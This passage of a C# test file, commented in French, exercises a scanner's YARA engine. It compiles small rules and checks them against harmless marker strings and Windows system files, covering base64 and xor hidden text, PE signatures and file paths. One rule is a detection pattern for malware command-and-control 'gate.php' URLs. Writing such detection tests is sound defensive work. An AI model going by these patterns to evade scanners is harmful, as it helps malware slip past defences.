                bytes.AddRange("MZ"u8.ToArray());
            }

            bytes.AddRange(Encoding.ASCII.GetBytes(body));
            bytes.AddRange(Encoding.Unicode.GetBytes("REMPART-YARA-ALPHA"));
            return bytes.ToArray();
        }

        byte[] positive = Build(true, "....REMxAyyyT2....");
        byte[] noMz = Build(false, "....REMxAyyyT2....");
        byte[] badHex = Build(true, "....REMxAyT2....");
        check("YARA : chaîne wide/nocase + hex à sauts/alternatives + uint16", Matches(positive, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 80,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : en-tête MZ absent → règle non déclenchée", Matches(noMz, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");
        check("YARA : saut hexadécimal trop court → règle non déclenchée", Matches(badHex, "Rempart_Test_Combo") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");

        byte[] reference = Encoding.ASCII.GetBytes("xx omega, omega; omega omegas zeta-marker");
        byte[] fewWords = Encoding.ASCII.GetBytes("xx omega, omegas omegaz zeta-marker omega1");
        check("YARA : référence de règle + #compte + @position + fullword", Matches(reference, "Rempart_Test_Reference") ? Verdict.Malicious : Verdict.Clean, 75,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : mots entiers insuffisants → règle non déclenchée", Matches(fewWords, "Rempart_Test_Reference") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");

        // Variables externes « filename / filepath / extension » (règles de signature-base écrites pour THOR).
        const string names = """
            rule Rempart_Test_Filename
            {
                strings:
                    $a = "rempart-nom-essai"
                condition:
                    $a and not filename icontains "legitime" and filepath contains "\\Temp" and extension == ".exe" and filename matches /^outil[0-9]+\./i
            }
            """;
        var named = YaraEngine.Load(new[] { ("noms.yar", names) });
        byte[] body = Encoding.ASCII.GetBytes("xx rempart-nom-essai xx");
        bool Named(string path) => named.Scan(body, body.Length, body.Length, null, FileKind.PE, path).Any(f => f.RuleId == "YARA.Rempart_Test_Filename");
        check("YARA : nom, chemin et extension du fichier (règle compilée)", named.RuleCount == 1 ? Verdict.Clean : Verdict.Suspicious, named.RuleCount,
            v => v == Verdict.Clean, "Clean");
        // Règle publique qui vise en fait une bibliothèque commune : un indice, pas une condamnation ; la même sous un autre nom garde ses points.
        int Points(string rule) => YaraEngine.Load(new[] { ("commune.yar", $"rule {rule} {{ strings: $a = \"rempart-nom-essai\" condition: $a }}") })
            .Scan(body, body.Length, body.Length, null, FileKind.PE).Sum(f => f.Score);
        (int common, int other) = (Points("MALPEDIA_Win_Bqtlock_Auto"), Points("MALPEDIA_Win_Autre_Auto"));
        check("YARA : règle qui reconnaît la bibliothèque standard de GCC", common is > 0 and <= 15 && other == 75 ? Verdict.Clean : Verdict.Suspicious, common,
            v => v == Verdict.Clean, "Clean");
        check("YARA : filename / filepath / extension / matches", Named(@"C:\Users\x\AppData\Local\Temp\OUTIL42.exe") ? Verdict.Malicious : Verdict.Clean, 75,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : exclusion « not filename icontains » respectée", Named(@"C:\Users\x\AppData\Local\Temp\outil42-legitime.exe") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");
        check("YARA : autre dossier → règle non déclenchée", Named(@"C:\Program Files\Essai\outil42.exe") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");

        // Boucles « for … of » (chaîne en cours : $, #, @) et « for … in » (variable).
        const string loops = """
            rule Rempart_Test_ForOf
            {
                strings:
                    $k1 = "clef-alpha"
                    $k2 = "clef-beta"
                condition:
                    for all of ($k*) : ( # >= 2 and @ < 200 )
            }

            rule Rempart_Test_ForIn
            {
                strings:
                    $m = "MARQUE"
                condition:
                    for any i in (1..#m) : ( uint8(@m[i] + 6) == 0x21 )
            }
            """;
        var looped = YaraEngine.Load(new[] { ("boucles.yar", loops) });
        bool Loop(string text, string rule)
        {
            byte[] d = Encoding.ASCII.GetBytes(text);
            return looped.Scan(d, d.Length, d.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA." + rule);
        }

        check("YARA : boucles for (2 règles compilées)", looped.RuleCount == 2 ? Verdict.Clean : Verdict.Suspicious, looped.RuleCount, v => v == Verdict.Clean, "Clean");
        check("YARA : for all of ($k*) : ( # et @ de chaque chaîne )",
            Loop("clef-alpha clef-beta clef-alpha clef-beta", "Rempart_Test_ForOf") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
        check("YARA : for all of → une chaîne trop rare, non déclenchée",
            Loop("clef-alpha clef-beta clef-alpha", "Rempart_Test_ForOf") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");
        check("YARA : for any i in (1..#m) : ( uint8(@m[i] + 6) )",
            Loop("MARQUE? MARQUE! fin", "Rempart_Test_ForIn") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
        check("YARA : for any i in → aucune occurrence ne convient",
            Loop("MARQUE? MARQUE. fin", "Rempart_Test_ForIn") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");

        // Chaînes en expression régulière : atome (texte fixe obligatoire) puis expression évaluée autour.
        const string regexes = """
            rule Rempart_Test_Regex
            {
                strings:
                    $url = /https?:\/\/[a-z0-9.\-]{3,40}\/gate\.php/
                    $tag = /ReMpArT-[0-9]{2,4}x/i
                condition:
                    $url and $tag
            }
            """;
        var rx = YaraEngine.Load(new[] { ("regex.yar", regexes) });
        bool Rx(string text)
        {
            byte[] d = Encoding.ASCII.GetBytes(text);
            return rx.Scan(d, d.Length, d.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA.Rempart_Test_Regex");
        }

        // Une expression prête occupe environ 1 Mo : elle n'est préparée que si son atome apparaît dans un fichier.
        int RxReady() => rx.Rules.SelectMany(r => r.Strings).Count(s => s.Regex is { Ready: true });
        check("YARA : expressions régulières au repos tant qu'elles ne servent pas",
            RxReady() == 0 && !Rx("un texte sans rapport") && RxReady() == 0 ? Verdict.Clean : Verdict.Suspicious, RxReady(), v => v == Verdict.Clean, "Clean");
        check("YARA : expressions régulières compilées", rx.RuleCount == 1 ? Verdict.Clean : Verdict.Suspicious, rx.RuleCount, v => v == Verdict.Clean, "Clean");
        check("YARA : expressions régulières (adresse + marque sans casse)",
            Rx("... http://serveur.exemple.invalid/gate.php ... rempart-123X ...") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
        check("YARA : expression régulière non satisfaite (nom d'hôte trop court)",
            Rx("... http://ab/gate.php ... rempart-123X ...") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");

        // Expression régulière sur du texte UTF-16 (« wide »), très courant dans les programmes Windows.
        var rxWide = YaraEngine.Load(new[] { ("wide.yar", "rule Rempart_Test_RegexWide { strings: $w = /RempartLarge-[0-9]{3}x/ wide condition: $w }") });
        bool RxWide(string text)
        {
            byte[] d = Encoding.ASCII.GetBytes("debut ").Concat(Encoding.Unicode.GetBytes(text)).Concat(Encoding.ASCII.GetBytes(" fin")).ToArray();
            return rxWide.Scan(d, d.Length, d.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA.Rempart_Test_RegexWide");
        }

        check("YARA : expression régulière sur texte UTF-16 trouvée", rxWide.RuleCount == 1 && RxWide("abc RempartLarge-123x def") ? Verdict.Malicious : Verdict.Clean,
            75, v => v == Verdict.Malicious, "Malicious");
        check("YARA : expression régulière UTF-16 non satisfaite", RxWide("abc RempartLarge-12x def") ? Verdict.Malicious : Verdict.Clean, 0,
            v => v == Verdict.Clean, "Clean");

        // Texte caché par encodage base64 ou brouillé par xor (adresses et commandes des vrais virus).
        const string encodedRules = """
            rule Rempart_Test_Base64 { strings: $b = "Rempart-marqueur-cache" base64 condition: $b }
            rule Rempart_Test_Xor { strings: $x = "Rempart-marqueur-xor" xor(0x01-0xff) condition: $x }
            """;
        var encEngine = YaraEngine.Load(new[] { ("enc.yar", encodedRules) });
        HashSet<string> Enc(byte[] d) => encEngine.Scan(d, d.Length, d.Length, null, FileKind.PE).Select(f => f.RuleId).ToHashSet();
        check("YARA : modificateurs base64 et xor (2 règles compilées)", encEngine.RuleCount == 2 ? Verdict.Clean : Verdict.Suspicious, encEngine.RuleCount,
            v => v == Verdict.Clean, "Clean");
        bool allShifts = true;
        for (int shift = 0; shift < 3; shift++)
        {
            string b64 = Convert.ToBase64String(Encoding.ASCII.GetBytes(new string('x', shift) + "Rempart-marqueur-cache" + "fin"));
            allShifts &= Enc(Encoding.ASCII.GetBytes("debut " + b64 + " fin")).Contains("YARA.Rempart_Test_Base64");
        }

        check("YARA : texte encodé en base64 trouvé (3 décalages possibles)", allShifts ? Verdict.Malicious : Verdict.Clean, 75,
            v => v == Verdict.Malicious, "Malicious");
        byte[] xored = Encoding.ASCII.GetBytes("Rempart-marqueur-xor").Select(b => (byte)(b ^ 0x5A)).ToArray();
        byte[] xorData = Encoding.ASCII.GetBytes("debut ").Concat(xored).Concat(Encoding.ASCII.GetBytes(" fin")).ToArray();
        check("YARA : texte brouillé par xor (clé 0x5A) trouvé", Enc(xorData).Contains("YARA.Rempart_Test_Xor") ? Verdict.Malicious : Verdict.Clean, 75,
            v => v == Verdict.Malicious, "Malicious");
        check("YARA : xor(0x01-0xff) ignore le texte en clair", Enc(Encoding.ASCII.GetBytes("debut Rempart-marqueur-xor fin")).Contains("YARA.Rempart_Test_Xor")
            ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");

        // Module pe (structure d'un programme Windows) et module hash, sur un vrai fichier système.
        const string peRules = """
            import "pe"
            import "hash"
            rule Rempart_Test_Pe
            {
                condition:
                    pe.is_pe and pe.is_dll() and pe.exports("CreateFileW") and pe.imports("ntdll.dll") > 0 and
                    pe.number_of_sections > 2 and pe.sections[0].name == ".text" and
                    pe.version_info["CompanyName"] icontains "microsoft" and pe.imphash() matches /^[0-9a-f]{32}$/ and
                    hash.md5(0, 2) == "ac6ad5d9b99757c3a878f2d275ace198" and hash.crc32(0, 2) == 0x8FB09B5D
            }
            rule Rempart_Test_Pe_Missing
            {
                condition:
                    pe.exports("RempartFonctionInexistante")
            }
            rule Rempart_Test_Pe_NotPe
            {
                condition:
                    pe.is_pe
            }
            """;
        var peEngine = YaraEngine.Load(new[] { ("pe.yar", peRules) });
        check("YARA : module pe et module hash (3 règles compilées)", peEngine.RuleCount == 3 ? Verdict.Clean : Verdict.Suspicious, peEngine.RuleCount,
            v => v == Verdict.Clean, "Clean");
        string kernel32 = Path.Combine(Environment.SystemDirectory, "kernel32.dll");
        if (File.Exists(kernel32))
        {
            byte[] k = File.ReadAllBytes(kernel32);
            var hits = peEngine.Scan(k, k.Length, k.Length, null, FileKind.PE).Select(f => f.RuleId).ToHashSet();
            check("YARA : pe.exports / imports / sections / version_info / imphash sur kernel32.dll",
                hits.Contains("YARA.Rempart_Test_Pe") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
            check("YARA : exportation absente → règle non déclenchée",
                hits.Contains("YARA.Rempart_Test_Pe_Missing") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");
        }

        // Signature Authenticode, ressources et en-tête Rich, avec l'écriture « pe.signatures [ i ] . subject » (espaces).
        const string signedRules = """
            import "pe"
            import "hash"
            rule Rempart_Test_PeSigned
            {
                condition:
                    pe.number_of_signatures > 0 and
                    for any i in ( 0 .. pe.number_of_signatures - 1 ) : (
                        pe.signatures [ i ] . subject contains "/O=Microsoft Corporation" and
                        pe.signatures [ i ] . serial matches /^[0-9a-f]{2}(:[0-9a-f]{2})+$/ ) and
                    for any r in ( 0 .. pe.number_of_resources - 1 ) : ( pe.resources [ r ] . type == pe.RESOURCE_TYPE_VERSION ) and
                    pe.rich_signature.length > 16 and hash.md5 ( pe.rich_signature.clear_data ) matches /^[0-9a-f]{32}$/
            }
            rule Rempart_Test_PeSigned_Other
            {
                condition:
                    for any i in ( 0 .. pe.number_of_signatures - 1 ) : ( pe.signatures [ i ] . subject contains "/CN=Rempart Faux Editeur" )
            }
            """;
        var signedEngine = YaraEngine.Load(new[] { ("signed.yar", signedRules) });
        check("YARA : signatures, ressources, en-tête Rich (2 règles compilées)", signedEngine.RuleCount == 2 ? Verdict.Clean : Verdict.Suspicious,
            signedEngine.RuleCount, v => v == Verdict.Clean, "Clean");
        string kernel = Path.Combine(Environment.SystemDirectory, "ntoskrnl.exe");
        if (File.Exists(kernel))
        {
            byte[] k = File.ReadAllBytes(kernel);
            var hits = signedEngine.Scan(k, k.Length, k.Length, null, FileKind.PE).Select(f => f.RuleId).ToHashSet();
            check("YARA : signataire « Microsoft Corporation » lu dans la signature de ntoskrnl.exe",
                hits.Contains("YARA.Rempart_Test_PeSigned") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
            check("YARA : autre signataire → règle non déclenchée",
                hits.Contains("YARA.Rempart_Test_PeSigned_Other") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");
        }

        byte[] notPe = Encoding.ASCII.GetBytes("MZ mais pas un programme Windows");
        check("YARA : pe.is_pe faux sur un contenu qui n'est pas un programme",
            peEngine.Scan(notPe, notPe.Length, notPe.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA.Rempart_Test_Pe_NotPe") ? Verdict.Malicious : Verdict.Clean,
            0, v => v == Verdict.Clean, "Clean");

        // Motif hexadécimal sans partie fixe au début : repère pris après le saut, vérification à rebours.
        const string late = """
            rule Rempart_Test_LateAtom
            {
                strings:
                    $h = { ?? ?? [2] 52 45 4D 50 41 }
                condition:
                    $h at 0
            }
            """;
        var lateEngine = YaraEngine.Load(new[] { ("tardif.yar", late) });
        bool Late(string text)
        {
            byte[] d = Encoding.ASCII.GetBytes(text);
            return lateEngine.Scan(d, d.Length, d.Length, null, FileKind.PE).Any(f => f.RuleId == "YARA.Rempart_Test_LateAtom");
        }

        check("YARA : motif sans début fixe compilé (repère après un saut)", lateEngine.RuleCount == 1 ? Verdict.Clean : Verdict.Suspicious, lateEngine.RuleCount,
            v => v == Verdict.Clean, "Clean");
        check("YARA : vérification à rebours, position exacte", Late("wxyzREMPA fin") ? Verdict.Malicious : Verdict.Clean, 75, v => v == Verdict.Malicious, "Malicious");
        check("YARA : vérification à rebours, octets manquants avant le repère", Late("xyREMPA fin") ? Verdict.Malicious : Verdict.Clean, 0, v => v == Verdict.Clean, "Clean");
    }
}
